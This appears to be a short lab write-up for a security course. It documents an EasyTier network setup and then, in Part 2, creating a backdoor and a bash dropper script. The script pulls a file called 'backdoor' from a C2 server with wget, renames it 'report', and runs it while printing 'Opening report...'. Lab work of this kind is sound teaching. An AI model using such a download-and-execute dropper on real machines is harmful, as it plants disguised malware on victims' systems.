<img src="https://github.com/user-attachments/assets/6ca783ab-fbd0-488b-b474-e05df3afd0e8" alt="image" />
Image showing part 1 requirements, obtaining christopher-lavalette-easyteir.service and moving it to the correct path

<img width="2547" height="780" alt="image" src="https://github.com/user-attachments/assets/ae56cfc4-3675-47a4-889f-48c762b9464d" />
Image showing the two easytier-cli peers

Part 2
<img width="1799" height="796" alt="image" src="https://github.com/user-attachments/assets/7f83cddd-5a62-4e70-98ec-7ad24e01e511" />
Screenshot showing the creation of backdoor 

<img width="558" height="334" alt="image" src="https://github.com/user-attachments/assets/a3687d24-1578-4316-9e8d-99d89dc2b937" />

```bash

#!/bin/bash

echo "[+] Downloading report..."
wget http://184.171.154.63:8080/backdoor -O report

if [ $? -eq 0 ]; then
    echo "[+] Download complete."
    chmod +x report
    echo "[+] Opening report..."
    ./report
else
    echo "[-] Download failed."
fi

```
The "download.sh" script that downloads the file hosted on the C2 server called "backdoor" and renames it to "report" on the container.